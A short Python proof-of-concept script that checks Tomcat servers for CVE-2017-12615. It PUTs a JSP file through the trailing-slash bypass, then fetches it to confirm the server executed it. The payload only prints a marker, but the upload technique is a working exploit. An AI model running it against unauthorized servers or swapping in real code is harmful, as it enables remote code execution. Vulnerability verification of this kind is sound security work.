#!/usr/bin/env python3
"""Read-only-ish retest for CVE-2017-12615 (Tomcat PUT JSP). Writes a harmless marker JSP to an authorized lab target."""
import argparse, json, urllib.request, urllib.error

def main():
    ap=argparse.ArgumentParser(); ap.add_argument("--base-url",required=True); ap.add_argument("--timeout",type=float,default=10); a=ap.parse_args()
    base=a.base_url.rstrip("/"); payload=b'<% out.println("GOFLOW_POC_OK"); %>'
    out={"cve":"CVE-2017-12615","base_url":base,"put_status":None,"get_status":None,"confirmed":False}
    try:
        req=urllib.request.Request(base+"/goflow-poc.jsp/",data=payload,method="PUT",headers={"User-Agent":"GoFlow-Retest/1.0","Content-Type":"application/octet-stream"})
        with urllib.request.urlopen(req,timeout=a.timeout) as r: out["put_status"]=r.status
        with urllib.request.urlopen(base+"/goflow-poc.jsp",timeout=a.timeout) as r:
            body=r.read(4096).decode("utf-8","replace"); out["get_status"]=r.status; out["confirmed"]="GOFLOW_POC_OK" in body
    except urllib.error.HTTPError as e:
        out["http_error"]=e.code; out["error"]=e.read(200).decode("utf-8","replace")
    except Exception as e: out["error"]=str(e)
    out["status"]="confirmed" if out["confirmed"] else "not_confirmed"
    print(json.dumps(out,ensure_ascii=False,indent=2)); return 0 if out["confirmed"] else 1
if __name__=="__main__": raise SystemExit(main())
